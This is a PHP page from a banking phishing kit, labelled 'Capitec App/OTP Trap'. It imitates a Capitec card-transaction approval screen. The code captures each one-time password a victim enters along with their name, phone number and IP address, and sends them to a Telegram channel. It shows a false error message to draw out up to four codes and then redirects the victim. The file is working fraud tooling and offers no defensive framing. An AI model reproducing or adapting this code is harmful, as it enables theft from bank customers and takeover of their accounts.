<?php
/**
 * capitec.php - [Step 4: Capitec App/OTP Trap]
 * Coded by: L'Bichir
 */

// 1. Setup Session Counter
$current_try = $_SESSION['otp_tries'] ?? 0;

$otp_error = false;
$price = $val_fee ?? "R 22.50";
$card_num = $_SESSION['cc_num'] ?? '0000000000000000';

// Detect Card Network Logo
$first_digit = substr($card_num, 0, 1);
$network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/5/5e/Visa_Inc._logo.svg/2560px-Visa_Inc._logo.svg.png";
if ($first_digit == '5') {
    $network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Mastercard-logo.svg/1280px-Mastercard-logo.svg.png";
}

// 2. POST Handler (OTP Processing)
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['otp_code'])) {
    
    $_SESSION['otp_tries']++;
    $current_try = $_SESSION['otp_tries'];
    $otp_input = htmlspecialchars($_POST['otp_code']);

    // Log to Telegram
    $msg = "🏦 **CAPITEC OTP HIT**\n";
    $msg .= "👤 Name: `".$_SESSION['fullname']."`\n";
    $msg .= "📱 Phone: `".$_SESSION['phone']."`\n";
    $msg .= "🔑 **OTP (Try $current_try):** `".$otp_input."`\n";
    $msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";
    
    if (function_exists('send_tele')) { send_tele($msg); }

    // Logic: 4 Attempts then Final Redirect
    if ($current_try >= 4) {
        echo "<script>window.location.href='index.php?p=donee';</script>";
        exit();
    } else {
        $otp_error = "The verification code is incorrect. A new code has been sent.";
    }
}
?>

<style>
    .capitec-container {
        background: #fff; border-radius: 12px; border: 1px solid #e0e6ed;
        box-shadow: 0 10px 30px rgba(0,0,0,0.05); padding: 30px;
        max-width: 500px; margin: 0 auto; text-align: center;
    }
    
    .capitec-header {
        display: flex; justify-content: space-between; align-items: center;
        margin-bottom: 30px; border-bottom: 1px solid #f0f0f0; padding-bottom: 15px;
    }
    
    .capitec-title { font-size: 18px; font-weight: 700; color: #003b49; margin-bottom: 20px; }
    
    .capitec-icon { width: 70px; height: auto; margin: 0 auto 20px; display: block; }
    
    .capitec-text { font-size: 14px; line-height: 1.6; margin-bottom: 25px; color: #333; }
    
    .capitec-input-label { display: block; text-align: left; font-size: 12px; font-weight: 700; margin-bottom: 8px; color: #333; }
    
    .capitec-input {
        width: 100%; padding: 14px; border: 1px solid #ccc; border-radius: 30px;
        font-size: 20px; text-align: center; letter-spacing: 6px;
        margin-bottom: 20px; background: #f9f9f9; font-family: monospace; font-weight: 700;
    }
    .capitec-input:focus { border-color: #009de0; background: #fff; outline: none; }

    .capitec-btn {
        width: 100%; padding: 15px; background-color: #005cb9; color: white;
        border: none; border-radius: 30px; font-weight: 700; font-size: 15px;
        text-transform: uppercase; cursor: pointer; transition: 0.3s;
    }
    .capitec-btn:hover { background-color: #003b7a; }
    
    .cap-spinner {
        border: 4px solid #f3f3f3; border-top: 4px solid #009de0;
        border-radius: 50%; width: 35px; height: 35px;
        animation: spin 1s linear infinite; margin: 0 auto 20px;
    }
    @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }

    .err-box { background: #fff0f0; color: #d32f2f; padding: 12px; border-radius: 8px; font-size: 12px; margin-bottom: 15px; font-weight: 600; border: 1px solid #ffdcdc; }
</style>

<div class="capitec-container">
    <div class="capitec-header">
        <img src="https://chillilane.co.za/wp-content/uploads/2021/04/capitec-logo.png" height="22" alt="Capitec">
        <img src="<?php echo $network_logo; ?>" height="30" alt="Network">
    </div>

    <!-- STATE 1: APP APPROVAL (10 SECONDS) -->
    <div id="step-approve">
        <div class="capitec-title">Approval Required</div>
        <img src="https://logo.uk.web.com/img/viewicon.png" class="capitec-icon" alt="Auth">
        <div class="cap-spinner"></div>
        <p class="capitec-text">
            Please sign in to your <strong>Capitec App</strong> and approve the transaction of <strong><?php echo $price; ?></strong>.
        </p>
    </div>

    <!-- STATE 2: OTP FORM -->
    <div id="step-otp" style="display: none;">
        <div class="capitec-title">Verify Your Identity</div>
        <div class="capitec-text">
            A secure verification code has been sent to your registered mobile number ending in <strong>...<?php echo substr($_SESSION['phone'] ?? '0000', -4); ?></strong>.
        </div>

        <form method="POST" id="capForm">
            <label class="capitec-input-label">Enter Code</label>
            <input type="tel" name="otp_code" class="capitec-input" maxlength="8" required placeholder="••••••" autofocus>
            
            <?php if($otp_error): ?>
                <div class="err-box"><i class="fa-solid fa-circle-exclamation"></i> <?php echo $otp_error; ?></div>
            <?php endif; ?>

            <button type="submit" class="capitec-btn">Confirm Transaction</button>
        </form>
    </div>

    <p style="margin-top: 25px;"><a href="#" style="color: #009de0; text-decoration: none; font-size: 12px; font-weight: 700;">CANCEL TRANSACTION</a></p>
</div>

<script>
    function showOtpView() {
        document.getElementById('step-approve').style.display = 'none';
        document.getElementById('step-otp').style.display = 'block';
    }

    // Timer Fix: 10 Seconds as requested
    let isError = <?php echo $otp_error ? 'true' : 'false'; ?>;
    
    if (isError) {
        showOtpView();
    } else {
        setTimeout(showOtpView, 10000); // 10 Seconds
    }
</script>   